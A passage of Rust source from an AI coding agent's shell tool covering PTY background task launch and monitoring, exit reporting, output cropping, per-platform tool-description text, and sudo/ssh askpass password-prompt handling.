            b.env("COLORTERM", "truecolor");
            return b;
        }
    }
    #[cfg(not(windows))]
    if shell_mode == ShellMode::Powershell {
        let mut b = portable_pty::CommandBuilder::new("pwsh");
        b.args(["-NoLogo", "-NoProfile", "-Command", effective_command]);
        b.cwd(cwd);
        b.env("TERM", "xterm-256color");
        b.env("COLORTERM", "truecolor");
        return b;
    }
    let mut b = crate::tools::bash_pty::builder_from_tokio_command(prepared, cwd);
    b.cwd(cwd);
    b
}

async fn launch_pty_background(
    runtime: Arc<BashRuntimeState>,
    session_id: String,
    task_kind: TaskKind,
    command: String,
    cwd: std::path::PathBuf,
    startup_observation_secs: u64,
    builder: portable_pty::CommandBuilder,
    ctx: &ToolContext,
    context_window: u32,
    initial_user_takeover: bool,
) -> ToolResult {
    let task_id = format!("job_{}", &uuid::Uuid::new_v4().simple().to_string()[..8]);
    let started = Instant::now();
    let started_at_ms = now_unix_ms();
    let session =
        match crate::tools::bash_pty::spawn_pty_builder(task_id.clone(), builder, &cwd, 120, 30) {
            Ok(session) => session,
            Err(error) => return err(format!("bash: PTY spawn failed: {error}")),
        };
    session.set_user_input_takeover(initial_user_takeover);
    let pid = session.pid().unwrap_or(0);
    let live = Arc::new(LiveBash {
        task_id: task_id.clone(),
        pid,
        session_id: session_id.clone(),
        command: command.clone(),
        phase: Mutex::new(LiveTaskPhase::Background(task_kind)),
        log_path: RwLock::new(None),
        total_lines_emitted: AtomicU64::new(0),
        last_reported_line: AtomicU64::new(0),
        hard_limit_secs: 0,
        started_at_ms,
        stop_origin: AtomicU8::new(0),
        timed_out: AtomicBool::new(false),
        started_at: started,
        kill: tokio_util::sync::CancellationToken::new(),
        early_promote: tokio_util::sync::CancellationToken::new(),
        progress: ctx.progress.clone(),
        ring_buffer: Arc::new(Mutex::new(VecDeque::new())),
        terminal_tx: new_terminal_channel(),
        log_rev_tx: new_log_rev_channel(),
        stdout_log_pending: std::sync::Mutex::new(String::new()),
        stderr_log_pending: std::sync::Mutex::new(String::new()),
    });
    runtime.register_live_bash(Arc::clone(&live));
    let bg_writer = tokio::time::timeout(
        Duration::from_secs(1),
        BackgroundLogWriter::create(&session_id, pid, ""),
    )
    .await
    .ok()
    .and_then(|r| r.ok());
    let log_path_display = bg_writer
        .as_ref()
        .map(|w| w.path_display())
        .unwrap_or_else(|| format!("jeikcode-back-{session_id}-{pid}.log"));
    live.promote_to_background(task_kind, &log_path_display);

    let coord_opt = runtime.coordinator();
    let _gate = coord_opt.as_ref().map(|c| c.enter_promotion_gate());
    if let Some(ref coord) = coord_opt {
        coord.register_task(jeikcode_kernel::task_coordinator::TrackedTaskEntry {
            task_id: task_id.clone(),
            kind: task_kind,
            pty: true,
            state: jeikcode_kernel::task_coordinator::LiveState::Running,
            command: command.clone(),
            pid,
            log_path: Some(log_path_display.clone()),
            hard_limit_secs: 0,
            started_at_ms,
            started_at: started,
            warning_sent: false,
            kill: live.kill.clone(),
        });
        if initial_user_takeover {
            coord.set_pty_input_owner(&task_id, true);
        }
    }
    drop(_gate);
    #[cfg(feature = "session")]
    if let Some((ledger_path, boot_id)) = runtime.task_ledger_binding() {
        let _ = crate::session::upsert_running_task_at(
            &ledger_path,
            crate::session::PersistedRunningTask {
                daemon_boot_id: boot_id,
                task_id: task_id.clone(),
                kind: task_kind,
                command: command.clone(),
                pid,
                log_path: log_path_display.clone(),
                started_at_ms,
                hard_limit_secs: 0,
            },
        );
    }

    spawn_pty_monitor(
        Arc::clone(&session),
        Arc::clone(&live),
        Arc::clone(&runtime),
        bg_writer,
    );

    let startup_observation = Duration::from_secs(startup_observation_secs.min(10));
    let deadline = Instant::now() + startup_observation;
    while Instant::now() < deadline && !session.is_closed() {
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    let initial_output = session.output_since(None, 65536).data;
    runtime.seed_pty_pulse_cursor(
        &task_id,
        session.output_end_offset(),
        session.input_seq(),
        session.input_totals().0,
        session.input_totals().1,
    );
    session.mark_pulse_baseline_ready();
    let norm_log = log_path_display.replace('\\', "/");
    let elapsed = started.elapsed().as_secs();
    let elapsed_display = jeikcode_kernel::task_coordinator::format_duration_compact(elapsed);
    let scheduling = jeikcode_kernel::task_coordinator::PTY_BACKGROUND_SCHEDULING_GUIDANCE;
    let template = format!(
        "\n--------------------------------------------------------------------------------\n\
         [Running in background]\n\
         Task ID: {task_id}\n\
         PID: {pid}\n\
         Elapsed: {elapsed_display}\n\
         Log Path: {norm_log}\n\n\
         PTY Control:\n\
         - If the command needs automated interactive input to continue, send:\n\
           `task_ctl(action=\"write_stdin\", task_id=\"{task_id}\", data=\"...\")`\n\
         - If the user needs to take over input manually, call:\n\
           `wait({{\"pty_to_user\": true, \"task_id\": \"{task_id}\"}})`\n\n\
         {scheduling}\n\
         --------------------------------------------------------------------------------"
    );
    let budgets = crate::tools::output_artifact::adaptive_tool_output_budgets(context_window);
    let sanitized =
        crate::tools::output_sanitizer::streamline_tool_output(initial_output.trim(), false, None);
    let body_budget = budgets
        .terminal_fold_bytes
        .saturating_sub(template.len().saturating_add(1024));
    let cropped = crop_text_utf8_edges(&sanitized, body_budget);
    let content = if cropped.is_empty() {
        template.trim_start_matches('\n').to_string()
    } else {
        format!("{cropped}{template}")
    };
    let mut result = ok(content);
    result.background_meta = Some(ToolBackgroundMeta {
        kind: task_kind,
        task_id,
        pid: Some(pid),
        log_path: Some(log_path_display),
        command: Some(command),
    });
    result
}

fn pty_update_cooldown_ms(burst_step: usize) -> u64 {
    const PTY_UPDATE_COOLDOWN_LADDER_MS: [u64; 5] = [0, 1500, 5000, 15000, 30000];
    PTY_UPDATE_COOLDOWN_LADDER_MS[burst_step.min(PTY_UPDATE_COOLDOWN_LADDER_MS.len() - 1)]
}

fn spawn_pty_monitor(
    session: Arc<crate::tools::bash_pty::PtySession>,
    live: Arc<LiveBash>,
    runtime: Arc<BashRuntimeState>,
    mut bg_writer: Option<BackgroundLogWriter>,
) {
    tokio::spawn(async move {
        let mut cursor = 0u64;
        let mut seen_input_seq = session.input_seq();
        let mut pending_update_since: Option<Instant> = None;
        let mut update_output_changed_at = Instant::now();
        let mut output_burst_step: usize = 0;
        let mut next_allowed_update_at: Option<Instant> = None;
        let mut closed_without_exit_since: Option<Instant> = None;
        const PTY_UPDATE_QUIET_MS: u64 = 350;
        const PTY_UPDATE_MAX_WAIT_MS: u64 = 1600;
        const PTY_EOF_EXIT_GRACE_MS: u64 = 2000;
        loop {
            if live.kill.is_cancelled() {
                session.kill();
            }
            let slice = session.output_since(Some(cursor), 65536);
            let mut output_changed = false;
            if !slice.data.is_empty() {
                cursor = slice.cursor;
                output_changed = true;
                if let Some(writer) = bg_writer.as_mut() {
                    let _ = writer.append(&slice.data).await;
                    let _ = writer.flush().await;
                }
                live.push_log_chunk(LogStream::Stdout, &slice.data);
                // 即使输出末尾没有换行符（如 `>>> ` 提示符），也立刻唤醒实时日志订阅者。
                live.bump_log_rev();
            }
            if !session.pulse_baseline_ready() {
                seen_input_seq = session.input_seq();
                pending_update_since = None;
                output_burst_step = 0;
                next_allowed_update_at = None;
            } else {
                let is_handoff = live
                    .background_kind()
                    .is_some_and(|kind| kind == TaskKind::UserHandoff);
                let user_owned = is_handoff || session.user_input_takeover();
                let new_events = session.input_events_since(seen_input_seq);
                let current_seq = session.input_seq();
                let mut arm_update = false;
                if current_seq > seen_input_seq {
                    // 用户接管期默认连续输入，不在单次输入后自动交还或打扰 Agent；
                    // Agent 新输入仅重置输出节流冷却以保持交互响应，不单独触发空更新卡，
                    // 也不在无新输出时重置 ProgressPulse 退避。
                    if !user_owned && !new_events.is_empty() {
                        output_burst_step = 0;
                        next_allowed_update_at = None;
                    }
                    seen_input_seq = current_seq;
                }
                if user_owned {
                    pending_update_since = None;
                    output_burst_step = 0;
                    next_allowed_update_at = None;
                } else if output_changed {
                    arm_update = true;
                }
                if output_changed {
                    if let Some(coord) = runtime.coordinator() {
                        coord.note_pty_activity(&live.task_id);
                    }
                }
                if arm_update && pending_update_since.is_none() {
                    pending_update_since = Some(Instant::now());
                    update_output_changed_at = Instant::now();
                }
                if let Some(pending_since) = pending_update_since {
                    if output_changed {
                        update_output_changed_at = Instant::now();
                    }
                    let now = Instant::now();
                    let cooldown_ready = next_allowed_update_at.map_or(true, |t| now >= t);
                    let quiet = update_output_changed_at.elapsed()
                        >= Duration::from_millis(PTY_UPDATE_QUIET_MS);
                    let max_wait =
                        pending_since.elapsed() >= Duration::from_millis(PTY_UPDATE_MAX_WAIT_MS);
                    if cooldown_ready && (quiet || max_wait) {
                        let still_running = matches!(
                            session.exit_state(),
                            crate::tools::bash_pty::PtyExitState::Running
                        ) && !session.is_closed();
                        if still_running
                            && runtime.has_unreported_pty_output(
                                &live.task_id,
                                session.output_end_offset(),
                            )
                        {
                            let task_kind =
                                live.background_kind().unwrap_or(TaskKind::DetachedService);
                            let elapsed = live.started_at.elapsed().as_secs();
                            let log_path = live.log_path();
                            if let Some((progress_summary, summary_text, _)) = runtime
                                .sample_pty_progress_summary(
                                    &live.task_id,
                                    task_kind,
                                    elapsed,
                                    live.pid,
                                    log_path.as_deref(),
                                    None,
                                )
                            {
                                if let Some(coord) = runtime.coordinator() {
                                    let event = jeikcode_kernel::task_coordinator::InterruptEvent {
                                        task_id: live.task_id.clone(),
                                        kind: task_kind,
                                        pty: true,
                                        input_owner: Some("agent".to_string()),
                                        event_kind: jeikcode_kernel::task_coordinator::SystemEventKind::TaskUpdate,
                                        command: live.command.clone(),
                                        exit_code: None,
                                        duration_secs: elapsed,
                                        log_path,
                                        summary_text,
                                        error_snippet: None,
                                        progress_summary: Some(progress_summary),
                                        is_terminal: false,
                                    };
                                    coord.push_task_update(vec![event]).await;
                                }
                                let cooldown_ms = pty_update_cooldown_ms(output_burst_step);
                                output_burst_step = output_burst_step.saturating_add(1).min(4);
                                next_allowed_update_at = if cooldown_ms > 0 {
                                    Some(Instant::now() + Duration::from_millis(cooldown_ms))
                                } else {
                                    None
                                };
                            }
                        }
                        pending_update_since = None;
                    }
                }
            }
            if matches!(
                session.exit_state(),
                crate::tools::bash_pty::PtyExitState::Exited { .. }
            ) {
                break;
            }
            // reader 已 EOF 但 child.wait() 仍未返回时给予短暂宽限获取真实 exit_code，超时后收尾避免永久 running。
            if session.is_closed() {
                let since = closed_without_exit_since.get_or_insert_with(Instant::now);
                if since.elapsed() >= Duration::from_millis(PTY_EOF_EXIT_GRACE_MS) {
                    break;
                }
            } else {
                closed_without_exit_since = None;
            }
            // 有新 PTY 输出时毫秒级唤醒并刷盘推送；保留 80ms 超时以驱动安静期定时状态。
            session.wait_for_update(cursor, 80).await;
        }
        for _ in 0..5 {
            tokio::time::sleep(Duration::from_millis(20)).await;
            let slice = session.output_since(Some(cursor), 512 * 1024);
            if slice.data.is_empty() {
                break;
            }
            cursor = slice.cursor;
            if let Some(writer) = bg_writer.as_mut() {
                let _ = writer.append(&slice.data).await;
            }
            live.push_log_chunk(LogStream::Stdout, &slice.data);
        }

        let exit_code = match session.exit_state() {
            crate::tools::bash_pty::PtyExitState::Exited { code } => code,
            crate::tools::bash_pty::PtyExitState::Running => None,
        };
        let reason = match live.stop_origin() {
            Some(StopOrigin::Agent) => TaskExitReason::AgentStop,
            Some(StopOrigin::User) => TaskExitReason::InternalUserStop,
            None => match exit_code {
                Some(0) => TaskExitReason::NormalExit { code: 0 },
                Some(code) => TaskExitReason::CommandErrorExit { code },
                None => TaskExitReason::ExternalKillOrSignal {
                    signal: None,
                    code: None,
                },
            },
        };
        let task_kind = live.background_kind().unwrap_or(TaskKind::DetachedService);
        let coord_opt = runtime.coordinator();
        let claimed_coord = coord_opt
            .as_ref()
            .is_some_and(|c| c.claim_task_exit(&live.task_id));
        live.mark_draining_exit();
        let duration_secs = live.started_at.elapsed().as_secs();
        if let Some(writer) = bg_writer.as_mut() {
            let stamp =
                format_termination_stamp(&reason, duration_secs, writer.total_lines_emitted());
            let _ = writer.stamp_termination(&stamp).await;
        }
        let log_path = live.log_path();
        let (_, _, tail_lines) = live.delta_tail_since_last_report(5);
        runtime.unregister_live_bash(live.pid);
        #[cfg(feature = "session")]
        let ledger_binding = runtime.task_ledger_binding();
        #[cfg(feature = "session")]
        if let Some((ref ledger_path, _)) = ledger_binding {
            let _ = crate::session::remove_running_task_at(ledger_path, &live.task_id);
        }
        let live_wakeup = coord_opt
            .as_ref()
            .is_some_and(|c| c.can_deliver_live_interrupt());
        let agent_stop = matches!(reason, TaskExitReason::AgentStop);
        let (agent_input, user_input) = session.input_totals();
        let pty_input_owner = if task_kind == TaskKind::UserHandoff || session.user_input_takeover()
        {
            Some("user".to_string())
        } else {
            Some("agent".to_string())
        };
        let pty_input_bytes = agent_input.saturating_add(user_input);
        if agent_stop {
            #[cfg(feature = "session")]
            if let Some((ref ledger_path, _)) = ledger_binding {
                record_closed_task_for_exit(
                    ledger_path,
                    &live,
                    task_kind,
                    &reason,
                    duration_secs,
                    log_path.as_deref(),
                    &tail_lines,
                    true,
                    pty_input_owner.clone(),
                    pty_input_bytes,
                );
            }
            if claimed_coord {
                if let Some(ref coord) = coord_opt {
                    coord.finish_task_without_interrupt(&live.task_id);
                }
            }
            live.publish_terminal(reason, duration_secs);
        } else {
            #[cfg(feature = "session")]
            if let Some((ref ledger_path, _)) = ledger_binding {
                record_closed_task_for_exit(
                    ledger_path,
                    &live,
                    task_kind,
                    &reason,
                    duration_secs,
                    log_path.as_deref(),
                    &tail_lines,
                    true,
                    pty_input_owner.clone(),
                    pty_input_bytes,
                );
            }
            if !live_wakeup && claimed_coord {
                if let Some(ref coord) = coord_opt {
                    coord.finish_task_without_interrupt(&live.task_id);
                }
            }
            live.publish_terminal(reason.clone(), duration_secs);
            if claimed_coord && live_wakeup {
                if let Some(ref coord) = coord_opt {
                    let final_state = match exit_code {
                        Some(code) => format!("exited (code {code})"),
                        None => "exited (code unknown)".to_string(),
                    };
                    let pty_detail = format!(
                        "PTY Final State: {final_state} | Input totals: you {agent_input} / user {user_input} bytes | Output total: {} bytes",
                        session.output_end_offset()
                    );
                    if let Some(event) = build_terminal_interrupt_event(
                        &live.task_id,
                        task_kind,
                        true,
                        pty_input_owner,
                        &live.command,
                        &reason,
                        duration_secs,
                        log_path,
                        &tail_lines,
                        Some(&pty_detail),
                    ) {
                        coord.push_interrupt_blocking_gate(event).await;
                        #[cfg(feature = "session")]
                        if let Some((ref ledger_path, _)) = ledger_binding {
                            let _ = crate::session::remove_pending_closure_at(
                                ledger_path,
                                &live.task_id,
                            );
                        }
                    }
                }
            }
        }
        let cleanup_task_id = live.task_id.clone();
        tokio::spawn(async move {
            tokio::time::sleep(Duration::from_secs(300)).await;
            crate::tools::bash_pty::remove(&cleanup_task_id);
        });
    });
}

#[cfg(feature = "session")]
#[allow(clippy::too_many_arguments)]
fn record_closed_task_for_exit(
    ledger_path: &std::path::Path,
    live: &LiveBash,
    task_kind: TaskKind,
    reason: &TaskExitReason,
    duration_secs: u64,
    log_path: Option<&str>,
    tail_lines: &[String],
    pty: bool,
    input_owner: Option<String>,
    input_bytes: u64,
) {
    let exit_code = match reason {
        TaskExitReason::NormalExit { code } | TaskExitReason::CommandErrorExit { code } => {
            Some(*code)
        }
        _ => None,
    };
    let close_reason = match reason {
        TaskExitReason::AgentStop => crate::session::CloseReason::AgentStopped,
        TaskExitReason::InternalUserStop => crate::session::CloseReason::Killed,
        TaskExitReason::HardTimeout => crate::session::CloseReason::HardTimeout,
        _ => crate::session::CloseReason::DetachedExited { exit_code },
    };
    let closed_at_ms = u64::try_from(crate::session::now_ms().max(0)).unwrap_or(0);
    let _ = crate::session::record_closed_task_at(
        ledger_path,
        crate::session::ClosedTaskRecord {
            task_id: live.task_id.clone(),
            kind: task_kind,
            command: live.command.clone(),
            close_reason,
            duration_secs,
            log_path: log_path.unwrap_or_default().to_string(),
            incremental_tail: tail_lines.join("\n"),
            closed_at_ms,
            pty,
            input_owner,
            input_bytes,
        },
    );
}

/// 将 `TaskExitReason` 与排空后的尾部日志构造为标准 `InterruptEvent`，供所有后台任务退出收口共用。
fn build_terminal_interrupt_event(
    task_id: &str,
    kind: TaskKind,
    pty: bool,
    input_owner: Option<String>,
    command: &str,
    reason: &TaskExitReason,
    duration_secs: u64,
    log_path: Option<String>,
    tail_lines: &[String],
    extra_detail: Option<&str>,
) -> Option<jeikcode_kernel::task_coordinator::InterruptEvent> {
    use jeikcode_kernel::task_coordinator::{
        format_duration_compact, InterruptEvent, SystemEventKind,
    };

    let tail_joined = tail_lines.join("\n");
    let log_display = log_path.as_deref().unwrap_or("-");
    let dur_display = format_duration_compact(duration_secs);
    let extra_line = extra_detail
        .map(|detail| format!("\n  - {detail}"))
        .unwrap_or_default();
    let (event_kind, exit_code, error_snippet, summary_text) = match reason {
        TaskExitReason::AgentStop => return None,
        TaskExitReason::NormalExit { code } => {
            let tail_block = if tail_joined.trim().is_empty() {
                String::new()
            } else {
                format!("\n  - Recent Output:\n{tail_joined}")
            };
            (
                SystemEventKind::TaskCompleted,
                Some(*code),
                None,
                format!(
                    "- Task [{task_id}]: Completed (Exit Code {code}, duration {dur_display})\n  - Log Path: {log_display}{extra_line}{tail_block}"
                ),
            )
        }
        TaskExitReason::CommandErrorExit { code } => {
            let empty_note = if *code == 1 && tail_joined.trim().is_empty() {
                "\n  - (Note: Exit Code 1 with empty output tail; verify whether terminated externally if unexpected.)"
            } else {
                ""
            };
            let snippet = (!tail_joined.trim().is_empty()).then(|| tail_joined.clone());
            let tail_block = if tail_joined.trim().is_empty() {
                String::new()
            } else {
                format!("\n  - Recent Output:\n{tail_joined}")
            };
            (
                SystemEventKind::TaskFailed,
                Some(*code),
                snippet,
                format!(
                    "- Task [{task_id}]: Failed (Exit Code {code}, duration {dur_display})\n  - Log Path: {log_display}{extra_line}{tail_block}{empty_note}"
                ),
            )
        }
        TaskExitReason::InternalUserStop => {
            let tail_block = if tail_joined.trim().is_empty() {
                String::new()
            } else {
                format!("\n  - Last Output Before Stop:\n{tail_joined}")
            };
            (
                SystemEventKind::UserTerminated,
                None,
                None,
                format!(
                    "- Task [{task_id}]: Manually Terminated by User (duration {dur_display})\n  - Log Path: {log_display}{extra_line}{tail_block}"
                ),
            )
        }
        TaskExitReason::HardTimeout => {
            let snippet = (!tail_joined.trim().is_empty()).then(|| tail_joined.clone());
            (
                SystemEventKind::HardTimeout,
                None,
                snippet,
                format!(
                    "- Task [{task_id}]: Killed at Hard Timeout (duration {dur_display})\n  - Log Path: {log_display}{extra_line}"
                ),
            )
        }
        TaskExitReason::ExternalKillOrSignal { signal, code } => {
            let sig_str = match (signal, code) {
                (Some(s), _) => format!("Signal {s}"),
                (None, Some(c)) => format!("Exit Code 0x{:08X}", *c as u32),
                _ => "External Termination".to_string(),
            };
            let snippet = (!tail_joined.trim().is_empty()).then(|| tail_joined.clone());
            let tail_block = if tail_joined.trim().is_empty() {
                String::new()
            } else {
                format!("\n  - Last Output:\n{tail_joined}")
            };
            (
                SystemEventKind::ExternalKilled,
                *code,
                snippet,
                format!(
                    "- Task [{task_id}]: Terminated Externally ({sig_str}, duration {dur_display})\n  - Log Path: {log_display}{extra_line}{tail_block}"
                ),
            )
        }
    };

    Some(InterruptEvent {
        task_id: task_id.to_string(),
        kind,
        pty,
        input_owner,
        event_kind,
        command: command.to_string(),
        exit_code,
        duration_secs,
        log_path,
        summary_text,
        error_snippet,
        progress_summary: None,
        is_terminal: true,
    })
}

fn floor_char_boundary(s: &str, max_bytes: usize) -> usize {
    if max_bytes >= s.len() {
        return s.len();
    }
    let mut idx = max_bytes;
    while idx > 0 && !s.is_char_boundary(idx) {
        idx -= 1;
    }
    idx
}

fn ceil_char_boundary(s: &str, start_bytes: usize) -> usize {
    if start_bytes >= s.len() {
        return s.len();
    }
    let mut idx = start_bytes;
    while idx < s.len() && !s.is_char_boundary(idx) {
        idx += 1;
    }
    idx
}

fn crop_text_utf8_edges(text: &str, max_bytes: usize) -> String {
    if text.len() <= max_bytes {
        return text.to_string();
    }
    if max_bytes < 160 {
        return text[..floor_char_boundary(text, max_bytes)].to_string();
    }
    let marker_reserve = 96usize;
    let content_budget = max_bytes.saturating_sub(marker_reserve);
    let head_budget = content_budget / 3;
    let tail_budget = content_budget.saturating_sub(head_budget);
    let head_end = floor_char_boundary(text, head_budget);
    let tail_start = ceil_char_boundary(text, text.len().saturating_sub(tail_budget));
    let omitted = tail_start.saturating_sub(head_end);
    let mut out = format!(
        "{}\n... [full output written to log, omitted {} bytes] ...\n{}",
        &text[..head_end],
        omitted,
        &text[tail_start..]
    );
    if out.len() > max_bytes {
        let cut = floor_char_boundary(&out, max_bytes);
        out.truncate(cut);
    }
    out
}

/// 两段式窗口自适应 20s 升后台返回组装：先根据模型上下文计算 `body_budget` 裁压正文，再焊接紧凑英文调度尾巴，保证总字节严格 `< terminal_fold_bytes`。
pub(crate) fn build_promoted_tool_output(
    _command: &str,
    task_id: &str,
    pid_info: &str,
    log_path: &str,
    _hard_limit_secs: u64,
    captured_output: &str,
    context_window: u32,
) -> String {
    let budgets = crate::tools::output_artifact::adaptive_tool_output_budgets(context_window);
    let norm_log = log_path.replace('\\', "/");
    let promote_secs = effective_promote_secs();
    let elapsed = jeikcode_kernel::task_coordinator::format_duration_compact(promote_secs);
    let scheduling = jeikcode_kernel::task_coordinator::BACKGROUND_SCHEDULING_GUIDANCE;
    let tail = format!(
        "\n--------------------------------------------------------------------------------\n\
         [Running in background]\n\
         Task ID: {task_id}\n\
         {pid_info}\n\
         Elapsed: {elapsed}\n\
         Log Path: {norm_log}\n\n\
         {scheduling}\n\n\
         Actions:\n\
         - If this task appears to be running much longer than expected or has become abnormal, stop it with:\n\
           `task_ctl(action=\"kill\", task_id=\"{task_id}\", reason=\"...\")`.\n\
         --------------------------------------------------------------------------------"
    );

    let sanitized =
        crate::tools::output_sanitizer::streamline_tool_output(captured_output.trim(), false, None);
    if sanitized.is_empty() {
        return tail.trim_start_matches('\n').to_string();
    }
    let body_budget = budgets
        .terminal_fold_bytes
        .saturating_sub(tail.len().saturating_add(1024));
    let cropped = crop_text_utf8_edges(&sanitized, body_budget);
    format!("{cropped}{tail}")
}

/// Whether the `bash` tool will actually route through a POSIX bash (Git Bash / MSYS2)
/// on THIS machine. The single source of truth for both the tool description AND the
/// system-prompt `Shell:` line, so the model is told the shell IT ACTUALLY GETS instead
/// of a hard-coded lie. `#[cfg(windows)]` consults the cached `detect_windows_bash()` —
/// its FIRST call runs up to a few synchronous, console-suppressed probes (`where bash`,
/// `where git`, then `reg query`), then memoizes; every later call (and `build_command`)
/// reuses the cache. Elsewhere the tool always uses a real `bash`, so the Windows
/// cmd-vs-bash fork does not apply and this is `false`.
pub(crate) fn windows_bash_active() -> bool {
    #[cfg(windows)]
    {
        detect_windows_bash().is_some()
    }
    #[cfg(not(windows))]
    {
        false
    }
}

/// Short label for the system-prompt `Shell:` line on Windows: the POSIX bash when one
/// is active, else cmd.exe. Pure (takes the flag) so it is unit-testable off Windows.
pub(crate) fn windows_shell_label(bash_present: bool) -> &'static str {
    if bash_present {
        "bash"
    } else {
        "cmd.exe"
    }
}

/// The `run_command` tool description for the current platform.
///
/// Canonical tool name is `run_command` (alias `bash` for old transcripts).
/// On Windows the interpreter may be Git Bash or cmd.exe; naming the real
/// shell here keeps the model from emitting the wrong syntax.
fn shell_tool_description(
    is_windows: bool,
    bash_present: bool,
    askpass_active: bool,
) -> &'static str {
    // Single-source the base paragraph so a Windows/Unix edit can't drift. A
    // macro (not a `const`) because `concat!` only splices literals.
    macro_rules! base {
        () => {
            "Run a shell command. \
             Prefer dedicated tools for file operations: `read` (also lists directories), `grep`, `glob`, `edit`, `write`; \
             use this tool only when a dedicated tool cannot cover the task. \
             For independent steps, issue parallel tool calls. \
             Long output is auto-folded to a head/tail preview with a recoverable artifact:// handle; \
             do not pipe it through `head`/`tail`/`sed` just to shorten it."
        };
    }
    macro_rules! hang_suffix {
        () => {
            "\n\
             Without `run_mode=\"pty\"` this shell has no keyboard: do not run interactive commands \
             (`tail -f`, `watch`, `ping` without `-c`); prefer non-interactive flags \
             (e.g. `--no-pager`, `-n`). For interactive CLI programs, use `run_mode=\"pty\"`."
        };
    }
    macro_rules! cmd_suffix {
        () => {
            "\n\
             Windows (cmd.exe): stay in cmd.exe and use cmd.exe syntax, not bash constructs \
             (no heredoc, `$(...)`, `printf '\\n'`, or git-bash `cmd //c`). Chain with `&&`; write \
             multi-line text (e.g. commit messages) to a temp file and pass it. Quote paths with spaces, \
             e.g. `if exist \"C:\\Program Files\"`."
        };
    }
    macro_rules! bash_suffix {
        () => {
            "\n\
             Windows (Git Bash/MSYS2): use bash syntax, not cmd.exe. Prefer forward-slash paths such as `C:/Windows`; \
             UNC paths use `//server/share$` or PowerShell `-LiteralPath`. Do not emit cmd.exe builtins \
             (`dir`, `type`, `copy`, `%VAR%`); use bash syntax (e.g. `$VAR`). Discard streams with \
             `>/dev/null`; under Git Bash `> nul` creates a file, not the null device."
        };
    }
    macro_rules! powershell_suffix {
        () => {
            "\n\
             For PowerShell: quote paths with spaces and use `-LiteralPath` for UNC shares."
        };
    }
    // Tell the model interactive password prompts work — ONLY when the askpass
    // helper is actually active (Unix interactive TUI). Without this the model
    // assumes the shell is non-interactive, rationalises "the password prompt
    // can't appear", and gives up on `ssh`/`sudo` instead of just running them.
    // With askpass the password is entered by the USER in a secure prompt (the
    // model never sees it), so the guidance is only truthful when it's wired.
    macro_rules! askpass_suffix {
        () => {
            "\n\
             Interactive password prompts ARE supported: `ssh user@host` or `sudo ...` surfaces a \
             secure prompt for the USER; you never see it. Run them normally — do NOT add \
             `-o BatchMode=yes`, `-n`, or `</dev/null`. The command blocks until the user answers; \
             allow enough timeout."
        };
    }
    if is_windows {
        if bash_present {
            concat!(
                base!(),
                hang_suffix!(),
                bash_suffix!(),
                powershell_suffix!()
            )
        } else {
            concat!(base!(), hang_suffix!(), cmd_suffix!(), powershell_suffix!())
        }
    } else if askpass_active {
        concat!(base!(), hang_suffix!(), askpass_suffix!())
    } else {
        concat!(base!(), hang_suffix!())
    }
}

/// Extract listening port numbers from initial background output (e.g. localhost:3000, port 8080).
fn detect_listening_ports_from_output(output: &str) -> Vec<u16> {
    let mut ports = Vec::new();
    for line in output.lines() {
        let lower = line.to_ascii_lowercase();
        if lower.contains("localhost:")
            || lower.contains("127.0.0.1:")
            || lower.contains("0.0.0.0:")
            || lower.contains("port ")
            || lower.contains("listening on")
        {
            for part in line.split(|c: char| !c.is_ascii_digit()) {
                if let Ok(p) = part.parse::<u16>() {
                    if (1024..=65535).contains(&p) && !ports.contains(&p) {
                        ports.push(p);
                    }
                }
            }
        }
    }
    ports
}

/// Set the five askpass/socket env vars on the command so sudo/ssh use our TUI
/// password prompt instead of fighting the TUI for /dev/tty.
#[cfg(unix)]
fn apply_askpass_env(cmd: &mut tokio::process::Command, env: &crate::askpass::server::AskpassEnv) {
    cmd.env("SUDO_ASKPASS", &env.askpass_script)
        .env("SSH_ASKPASS", &env.askpass_script)
        .env("SSH_ASKPASS_REQUIRE", "force")
        .env("JEIKCODE_ASKPASS_SOCK", &env.sock_path)
        .env("JEIKCODE_ASKPASS_TOKEN", &env.token);
}

/// Rewrite `sudo` command words to `sudo -A` so the askpass helper is actually used.
///
/// macOS sudo (and some Linux sudoers configs) does NOT auto-invoke `SUDO_ASKPASS` just
/// because no tty is available — it needs an explicit `-A`. Models write plain `sudo`, so
/// without this they hit "sudo: a terminal is required to read the password". Only called
/// when the askpass helper is active (`current_env()` is `Some`).
///
/// `sudo` is matched only in COMMAND POSITION (string start, or after a shell separator
/// `; | & ( { \n`), never inside quotes or as an argument. `-A` is skipped when the sudo
/// invocation already carries `-A`/`--askpass`, `-n`/`--non-interactive` (explicit
/// no-prompt — adding `-A` would wrongly make it prompt), or `-S`/`--stdin`.
#[cfg(unix)]
fn rewrite_sudo_for_askpass(command: &str) -> String {
    let mut out = String::with_capacity(command.len() + 8);
    let mut in_single = false;
    let mut in_double = false;
    let mut cmd_start = true;
    let mut i = 0;
    while i < command.len() {
        let c = command[i..].chars().next().unwrap();
        let clen = c.len_utf8();
        if in_single {
            out.push(c);
            if c == '\'' {
                in_single = false;
            }
            i += clen;
            cmd_start = false;
            continue;
        }
        if in_double {
            out.push(c);
            if c == '"' {
                in_double = false;
            }
            i += clen;
            cmd_start = false;
            continue;
        }
        match c {
            '\'' => {
                in_single = true;
                out.push(c);
                cmd_start = false;
            }
            '"' => {
                in_double = true;
                out.push(c);
                cmd_start = false;
            }
            ';' | '|' | '&' | '(' | '{' | '\n' => {
                out.push(c);
                cmd_start = true;
            }
            _ if c.is_whitespace() => {
                out.push(c); // leading whitespace doesn't end command position
            }
            _ => {
                if cmd_start
                    && command[i..].starts_with("sudo")
                    && command[i + 4..]
                        .chars()
                        .next()
                        .is_some_and(|n| n.is_whitespace())
                    && !sudo_opts_have_askpass_or_noninteractive(&command[i + 4..])
                {
                    out.push_str("sudo -A");
                    i += 4;
                    cmd_start = false;
                    continue;
                }
                out.push(c);
                cmd_start = false;
            }
        }
        i += clen;
    }
    out
}

/// True if the option run immediately after `sudo` already contains `-A`/`--askpass`,
/// `-n`/`--non-interactive`, or `-S`/`--stdin`. Scans leading option tokens (consuming the
/// argument of arg-taking short options like `-u`), stopping at the command word.
#[cfg(unix)]
fn sudo_opts_have_askpass_or_noninteractive(rest: &str) -> bool {
    const ARG_TAKING: &[char] = &['u', 'g', 'p', 'U', 'C', 'c', 'h', 'r', 't', 'T', 'R'];
    let mut tokens = rest.split_whitespace();
    while let Some(tok) = tokens.next() {
        if matches!(tok, ";" | "|" | "&" | "&&" | "||") {
            break;
        }
        if let Some(long) = tok.strip_prefix("--") {
            match long {
